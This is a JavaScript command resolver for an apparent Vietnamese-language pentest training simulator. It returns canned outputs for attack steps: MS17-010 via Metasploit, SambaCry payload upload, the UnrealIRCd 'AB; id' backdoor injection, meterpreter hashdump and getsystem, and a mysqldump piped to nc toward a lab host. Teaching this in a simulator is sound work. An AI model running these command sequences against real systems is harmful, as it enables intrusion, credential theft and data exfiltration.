window.CommandResolver = (function () {
  let state = createInitialState();

  function createInitialState() {
    return {
      msfConfig: {
        RHOSTS: "",
        LHOST: "",
        PAYLOAD: "windows/meterpreter/reverse_tcp",
        SMBUser: "",
        SMBPass: ""
      }
    };
  }

  function resetState() {
    state = createInitialState();
    if (window.KaliShellSim) window.KaliShellSim.resetFs();
    if (window.SshLabSim) window.SshLabSim.resetState();
    if (window.FtpWebSim) window.FtpWebSim.resetState();
    if (window.RemediationSim) window.RemediationSim.resetState();
  }

  function reply(output, ok = true, nextShell = null) {
    return { output, ok, nextShell };
  }

  function resolve(rawCmd, currentShell) {
    const cmd = rawCmd.trim().replace(/\s+/g, " ");
    const lower = cmd.toLowerCase();

    if (currentShell === "kali") return resolveInKali(cmd, lower);
    if (currentShell === "smb") return resolveInSmb(cmd, lower);
    if (currentShell === "ftp") return window.FtpWebSim.resolveInFtpShell(cmd, lower);
    if (currentShell === "irc_nc") return resolveInIrcNc(cmd, lower);
    if (currentShell === "victim_root" || currentShell === "sambacry_shell") return resolveInVictimRoot(cmd, lower);
    if (currentShell === "msf") return resolveInMsfRoot(cmd, lower);
    if (currentShell === "msf_exploit") return resolveInMsfExploit(cmd, lower);
    if (currentShell === "msf_ssh_enum") return window.SshLabSim.resolveInMsfSshEnum(cmd, lower);
    if (currentShell === "msf_ssh_pubkey") return window.SshLabSim.resolveInMsfSshPubkey(cmd, lower);
    if (currentShell === "ubuntu_ssh") return window.SshLabSim.resolveInUbuntuSsh(cmd, lower);
    if (currentShell === "msf_ssh") return resolveInMsfSsh(cmd, lower);
    if (currentShell === "meterpreter") return resolveInMeterpreter(cmd, lower);
    if (currentShell === "cmd") return resolveInWindowsCmd(cmd, lower);

    return reply(`zsh: command not found: ${cmd.split(" ")[0]}`, false);
  }

  function resolveInKali(cmd, lower) {
    if (lower === "msfconsole" || lower.startsWith("msfconsole ")) {
      state.msfConfig = createInitialState().msfConfig;
      return reply(window.LabData.COMMANDS["msfconsole"], true, "msf");
    }
    if (lower === "help") {
      return reply(window.LabData.COMMANDS["help"], true);
    }

    if (window.RemediationSim) {
      const remRes = window.RemediationSim.handleRemediationCmd(cmd, lower);
      if (remRes) return remRes;
    }

    if (window.SshLabSim) {
      const sshRes = window.SshLabSim.handleKaliSshCmd(cmd, lower);
      if (sshRes) return sshRes;
    }

    if (window.FtpWebSim) {
      const ftpRes = window.FtpWebSim.handleKaliFtpWebCmd(cmd, lower);
      if (ftpRes) return ftpRes;
    }

    if (lower.startsWith("gcc ") && lower.includes("payload.so")) {
      return reply(window.LabData.COMMANDS["gcc -shared -fPIC -nostartfiles -o payload.so shell.c"]);
    }
    if (lower.startsWith("smbclient ") && lower.includes("/tmp") && lower.includes("put payload.so")) {
      return reply(window.LabData.COMMANDS['smbclient //192.168.202.136/tmp -N -c "put payload.so"']);
    }
    if (lower.startsWith("python3 exploit.py")) {
      return reply(window.LabData.COMMANDS["python3 exploit.py -t 192.168.202.136 -e /tmp/payload.so"], true, "sambacry_shell");
    }
    if (lower.startsWith("nc ") && (cmd.includes("6667") || lower.includes("6667"))) {
      return reply(window.LabData.COMMANDS["nc -nv 192.168.202.137 6667"], true, "irc_nc");
    }
    if (lower === "ab; id") {
      return reply(window.LabData.COMMANDS["AB; id"]);
    }
    if (lower.startsWith("python3 exploit_irc.py") || lower.startsWith("ab; bash")) {
      return reply(window.LabData.COMMANDS["python3 exploit_irc.py"], true, "victim_root");
    }

    // 1. Block out-of-order sub-shell commands when still in Kali ZSH
    if (lower.startsWith("get ")) {
      return reply(`zsh: command not found: get\n[!] Logic Lab: Chưa kết nối SMB! Hãy chạy 'smbclient //192.168.202.136/public -N' trước.`, false);
    }
    if (lower.startsWith("use ")) {
      return reply(`zsh: command not found: use\n[!] Logic Lab: Chưa khởi động Metasploit! Hãy chạy lệnh 'msfconsole' trước.`, false);
    }
    if (lower.startsWith("set ")) {
      return reply(`[!] Logic Lab: Không thể dùng 'set' của Metasploit ngoài ZSH. Hãy chạy 'msfconsole' -> 'use exploit/windows/smb/ms17_010_psexec' trước!`, false);
    }
    if (lower === "exploit" || lower === "run") {
      return reply(`zsh: command not found: ${lower}\n[!] Logic Lab: Chưa vào Metasploit và chưa cấu hình mục tiêu!\n    Trình tự đúng: msfconsole -> use exploit/... -> set RHOSTS/LHOST -> exploit`, false);
    }
    if (lower === "getuid" || lower === "sysinfo" || lower === "hashdump") {
      return reply(`zsh: command not found: ${lower}\n[!] Logic Lab: Lệnh này chỉ chạy được trong phiên 'meterpreter >' sau khi exploit thành công!`, false);
    }
    if (lower === "shell") {
      return reply(`zsh: command not found: shell\n[!] Logic Lab: Bạn phải chiếm được phiên 'meterpreter >' trên Windows 7 trước khi mở 'shell'!`, false);
    }
    if (lower === "net user" || lower.startsWith("net ")) {
      return reply(`zsh: command not found: net\n[!] Logic Lab: 'net user' là lệnh của Windows CMD (C:\\Windows\\system32>). Hãy chạy 'shell' từ Meterpreter trước!`, false);
    }
    if (lower === "ipconfig") {
      return reply(`zsh: command not found: ipconfig (Trên Kali dùng 'ifconfig' hoặc 'ip a')`, false);
    }

    // 2. Delegate to KaliShellSim for real Kali Linux commands & dynamic tool parsing
    if (window.KaliShellSim) {
      const simRes = window.KaliShellSim.parseKaliCommand(cmd);
      if (simRes) {
        return reply(simRes.output, simRes.ok !== false, simRes.nextShell || null);
      }
    }

    return reply(`zsh: command not found: ${cmd.split(" ")[0]}`, false);
  }

  function resolveInIrcNc(cmd, lower) {
    if (lower === "ab; id") {
      return reply(window.LabData.COMMANDS["AB; id"]);
    }
    if (lower.startsWith("ab; bash") || lower.startsWith("ab;")) {
      return reply(window.LabData.COMMANDS["python3 exploit_irc.py"], true, "victim_root");
    }
    if (lower === "exit" || lower === "quit") {
      return reply("", true, "kali");
    }
    return reply(`:irc.Metasploitable.LAN 421 ${cmd.split(" ")[0]} :Unknown command (Gõ 'AB; id' hoặc 'exit')`, false);
  }

  function resolveInVictimRoot(cmd, lower) {
    if (lower === "whoami") return reply(window.LabData.COMMANDS["whoami"]);
    if (lower === "id") return reply(window.LabData.COMMANDS["id"]);
    if (lower === "uname -a" || lower === "uname") return reply(window.LabData.COMMANDS["uname -a"]);
    if (lower.includes("show databases")) return reply(window.LabData.COMMANDS['mysql -u root -e "show databases;"']);
    if (lower.includes("mysqldump")) return reply(window.LabData.COMMANDS["mysqldump -u root -p'' --all-databases | nc 192.168.202.134 9999"]);
    if (lower === "pwd") return reply("/");
    if (lower === "ls" || lower === "ls -la") {
      return reply("bin   cdrom  etc   initrd      lib    mnt  proc  sbin  sys  usr  vmlinuz\nboot  dev    home  initrd.img  media  opt  root  srv   tmp  var");
    }
    if (lower === "exit" || lower === "quit") {
      return reply("[*] Connection to 192.168.202.132 closed.", true, "kali");
    }
    return reply(`bash: ${cmd.split(" ")[0]}: command not found (Gõ 'whoami', 'mysql -u root -e "show databases;"' hoặc 'exit')`, false);
  }

  function resolveInSmb(cmd, lower) {
    if (lower === "ls" || lower === "dir") return reply(window.LabData.COMMANDS["ls"] || "payload.so  tmp");
    if (lower === "put payload.so") {
      return reply("putting file payload.so as \\payload.so (1240.2 kb/s)\n[+] Upload payload.so completed successfully!");
    }
    if (lower === "get secret.txt" || lower === "mget secret.txt") {
      if (window.KaliShellSim) window.KaliShellSim.addFile("secret.txt", "Day la file bi lo hong SMB");
      return reply("getting file \\secret.txt of size 27 as secret.txt\n[+] File downloaded successfully!");
    }
    if (lower === "get passwords.txt") {
      if (window.KaliShellSim) window.KaliShellSim.addFile("passwords.txt", "admin:P@ssw0rd123 | hacker:1234");
      return reply(window.LabData.COMMANDS["get passwords.txt"]);
    }
    if (lower === "get config.bak") {
      if (window.KaliShellSim) window.KaliShellSim.addFile("config.bak", "[global] workgroup = WORKGROUP | map to guest = Bad User");
      return reply(window.LabData.COMMANDS["get config.bak"]);
    }
    if (lower.startsWith("get ")) {
      return reply(`NT_STATUS_OBJECT_NAME_NOT_FOUND opening remote file \\${cmd.slice(4).trim()}`, false);
    }
    if (lower === "pwd") return reply(`Current directory is \\\\192.168.202.136\\public\\`);
    if (lower === "help" || lower === "?") return reply(`SMB commands: ls, dir, get secret.txt, get passwords.txt, get config.bak, pwd, exit`);
    if (lower === "exit" || lower === "quit") return reply("", true, "kali");

    return reply(`${cmd.split(" ")[0]}: command not found trong SMB shell. (Gõ 'ls', 'get secret.txt', hoặc 'exit' để ra Kali)`, false);
  }

  function resolveInMsfRoot(cmd, lower) {
    if (
      lower === "use exploit/windows/smb/ms17_010_psexec" ||
      lower === "use exploit/windows/smb/ms17_010_eternalblue" ||
      lower === "use 0" ||
      lower === "use 1"
    ) {
      return reply(window.LabData.COMMANDS["use exploit/windows/smb/ms17_010_psexec"], true, "msf_exploit");
    }
    if (lower === "use auxiliary/scanner/ssh/ssh_enumusers") {
      return reply(window.LabData.COMMANDS["use auxiliary/scanner/ssh/ssh_enumusers"], true, "msf_ssh_enum");
    }
    if (lower === "use auxiliary/scanner/ssh/ssh_login_pubkey") {
      return reply(window.LabData.COMMANDS["use auxiliary/scanner/ssh/ssh_login_pubkey"], true, "msf_ssh_pubkey");
    }
    if (lower.startsWith("set ") || lower === "exploit" || lower === "run" || lower === "show options" || lower === "options") {
      return reply(`[-] Chưa chọn module khai thác! Hãy chạy lệnh: use exploit/windows/smb/ms17_010_psexec trước.`, false);
    }
    if (lower.startsWith("search ")) {
      return reply(`Matching Modules:\n  0  exploit/windows/smb/ms17_010_eternalblue\n  1  exploit/windows/smb/ms17_010_psexec`);
    }
    if (lower === "banner") return reply(window.LabData.COMMANDS["msfconsole"]);
    if (lower === "help" || lower === "?") return reply(`Msf6 commands: search ms17_010, use exploit/windows/smb/ms17_010_psexec, exit`);
    if (lower === "exit" || lower === "quit") return reply("", true, "kali");

    return reply(`[-] Unknown command: ${cmd.split(" ")[0]}. Hãy gõ 'use exploit/windows/smb/ms17_010_psexec'`, false);
  }

  function resolveInMsfExploit(cmd, lower) {
    if (lower.startsWith("set ") || lower.startsWith("setg ")) {
      const parts = cmd.split(" ");
      if (parts.length >= 3) {
        const key = parts[1].toUpperCase();
        const val = parts.slice(2).join(" ");
        if (key === "RHOSTS" || key === "RHOST") state.msfConfig.RHOSTS = val;
        else if (key === "LHOST") state.msfConfig.LHOST = val;
        else if (key === "PAYLOAD") state.msfConfig.PAYLOAD = val;
        else if (key === "SMBUSER") state.msfConfig.SMBUser = val;
        else if (key === "SMBPASS") state.msfConfig.SMBPass = val;
        return reply(`${parts[1]} => ${val}`);
      }
    }
    if (lower === "show options" || lower === "options" || lower === "info") {
      const c = state.msfConfig;
      return reply(`Module options (exploit/windows/smb/ms17_010_psexec):\n   Name      Current Setting  Required\n   ----      ---------------  --------\n   RHOSTS    ${(c.RHOSTS || "(chưa đặt)").padEnd(15)}  yes\n   LHOST     ${(c.LHOST || "(chưa đặt)").padEnd(15)}  yes\n   PAYLOAD   ${c.PAYLOAD}\n   SMBUser   ${c.SMBUser || "(trống)"}\n   SMBPass   ${c.SMBPass || "(trống)"}`);
    }
    if (lower === "check") {
      if (state.msfConfig.RHOSTS !== "192.168.202.137") return reply(`[-] Hãy đặt 'set RHOSTS 192.168.202.137' trước khi check!`, false);
      return reply(`[+] 192.168.202.137:445 - The target is vulnerable to MS17-010 (CVE-2017-0143)!`);
    }
    if (lower === "exploit" || lower === "run" || lower.startsWith("exploit ")) {
      const missing = [];
      if (state.msfConfig.RHOSTS !== "192.168.202.137") missing.push("set RHOSTS 192.168.202.137");
      if (state.msfConfig.LHOST !== "192.168.202.132") missing.push("set LHOST 192.168.202.132");
      if (state.msfConfig.SMBUser !== "hacker") missing.push("set SMBUser hacker");
      if (state.msfConfig.SMBPass !== "1234") missing.push("set SMBPass 1234");
      if (missing.length > 0) {
        return reply(`[-] Msf::OptionValidateError Chưa cấu hình đủ tham số cho module ms17_010_psexec!\n[!] Bạn cần chạy các lệnh phía trên còn thiếu:\n    ${missing.join("\n    ")}`, false);
      }
      return reply(window.LabData.COMMANDS["exploit"], true, "meterpreter");
    }
    if (lower === "back") return reply("", true, "msf");
    if (lower === "exit" || lower === "quit") return reply("", true, "kali");

    return reply(`[-] Unknown/Invalid command: ${cmd}. (Hãy 'set RHOSTS ...', 'set LHOST ...' rồi 'exploit')`, false);
  }

  function resolveInMeterpreter(cmd, lower) {
    if (lower === "getuid") return reply(window.LabData.COMMANDS["getuid"]);
    if (lower === "sysinfo") return reply(window.LabData.COMMANDS["sysinfo"]);
    if (lower === "hashdump") return reply(window.LabData.COMMANDS["hashdump"]);
    if (lower === "getsystem") return reply("...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).");
    if (lower === "getprivs") return reply("Enabled Process Privileges:\n  SeDebugPrivilege\n  SeImpersonatePrivilege\n  SeTcbPrivilege");
    if (lower === "ipconfig" || lower === "ifconfig") return reply(window.LabData.COMMANDS["ipconfig"]);
    if (lower === "pwd" || lower === "getwd") return reply("C:\\Windows\\system32");
    if (lower === "ps") {
      return reply(`Process List\n PID   PPID  Name            Arch  User\n ---   ----  ----            ----  ----\n 4     0     System          x86   NT AUTHORITY\\SYSTEM\n 648   612   powershell.exe  x86   NT AUTHORITY\\SYSTEM`);
    }
    if (lower === "shell") return reply(window.LabData.COMMANDS["shell"], true, "cmd");
    if (lower === "whoami" || lower === "net user") {
      return reply(`[-] Unknown command: ${cmd}. Bạn đang ở 'meterpreter >', hãy gõ 'shell' trước để vào Windows CMD!`, false);
    }
    if (lower === "help" || lower === "?") return reply(`Meterpreter commands: getuid, sysinfo, getprivs, getsystem, ps, hashdump, ipconfig, pwd, shell, exit`);
    if (lower === "exit" || lower === "quit" || lower === "background") return reply("", true, "msf_exploit");

    return reply(`[-] Unknown Meterpreter command: ${cmd}. (Gõ 'getuid', 'sysinfo', 'shell' hoặc 'exit')`, false);
  }

  function resolveInWindowsCmd(cmd, lower) {
    if (lower === "whoami") return reply(window.LabData.COMMANDS["whoami"]);
    if (lower === "whoami /priv" || lower === "whoami /all") {
      return reply("PRIVILEGES INFORMATION\n----------------------\nPrivilege Name                State\n============================= =======\nSeDebugPrivilege              Enabled\nSeImpersonatePrivilege        Enabled");
    }
    if (lower === "net user") return reply(window.LabData.COMMANDS["net user"]);
    if (lower === "net localgroup administrators") return reply("Alias name     administrators\nMembers\n-------------------------------------------------------------------------------\nAdministrator\nhacker\nThe command completed successfully.");
    if (lower === "ipconfig" || lower === "ipconfig /all") return reply(window.LabData.COMMANDS["ipconfig"]);
    if (lower === "systeminfo") return reply("Host Name:                 WIN7-PC\nOS Name:                   Microsoft Windows 7 Ultimate\nOS Version:                6.1.7601 Service Pack 1 Build 7601\nSystem Type:               X86-based PC");
    if (lower === "tasklist") return reply("Image Name                     PID Session Name\n========================= ======== ================\nSystem                           4 Services\nsmss.exe                       492 Services\ncmd.exe                        648 Services");
    if (lower === "hostname") return reply("WIN7-PC");
    if (lower === "ver") return reply("Microsoft Windows [Version 6.1.7601]");
    if (lower === "dir") {
      return reply(` Directory of C:\\Windows\\system32\n11/11/2026  03:10 PM           301,568 cmd.exe\n11/11/2026  03:10 PM    <DIR>          drivers`);
    }
    if (lower === "exit" || lower === "quit") return reply("", true, "meterpreter");

    return reply(`'${cmd.split(" ")[0]}' is not recognized as an internal or external command,\noperable program or batch file.`, false);
  }

  function resolveInMsfSsh(cmd, lower) {
    if (lower === "id") {
      return reply("uid=1000(msfadmin) gid=1000(msfadmin) groups=4(adm),20(dialout),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev),107(fuse),111(lpadmin),112(admin),119(sambashare),1000(msfadmin)");
    }
    if (lower === "whoami") return reply("msfadmin");
    if (lower === "hostname") return reply("metasploitable");
    if (lower === "pwd") return reply("/home/msfadmin");
    if (lower === "uname" || lower === "uname -a") {
      return reply("Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux");
    }
    if (lower.startsWith("netstat")) {
      return reply(
        `(Not all processes could be identified, non-owned process info will not be shown, you would have to be root to see it all.)\n` +
        `Active Internet connections (only servers)\n` +
        `Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name\n` +
        `tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      -\n` +
        `tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -\n` +
        `tcp        0      0 0.0.0.0:23              0.0.0.0:*               LISTEN      -\n` +
        `tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      -\n` +
        `tcp        0      0 0.0.0.0:139             0.0.0.0:*               LISTEN      -\n` +
        `tcp        0      0 0.0.0.0:445             0.0.0.0:*               LISTEN      -\n` +
        `tcp        0      0 0.0.0.0:3306            0.0.0.0:*               LISTEN      -\n` +
        `tcp        0      0 0.0.0.0:6667            0.0.0.0:*               LISTEN      -`
      );
    }
    if (lower === "ls" || lower === "ls -la") {
      return reply("drwxr-xr-x 5 msfadmin msfadmin 4096 Dec 28 10:15 .\ndrwxr-xr-x 6 root     root     4096 Apr 16 2010 ..\n-rw-r--r-- 1 msfadmin msfadmin  220 Apr 16 2010 .bash_logout\n-rw-r--r-- 1 msfadmin msfadmin 2940 Apr 16 2010 .bashrc");
    }
    if (lower === "exit" || lower === "logout" || lower === "quit") {
      return reply("Connection to 192.168.56.104 closed.", true, "kali");
    }
    return reply(`bash: ${cmd.split(" ")[0]}: command not found (Gõ 'id', 'netstat -tlpn', 'whoami', 'uname -a', hoặc 'exit')`, false);
  }

  return { resolve, resetState };
})();
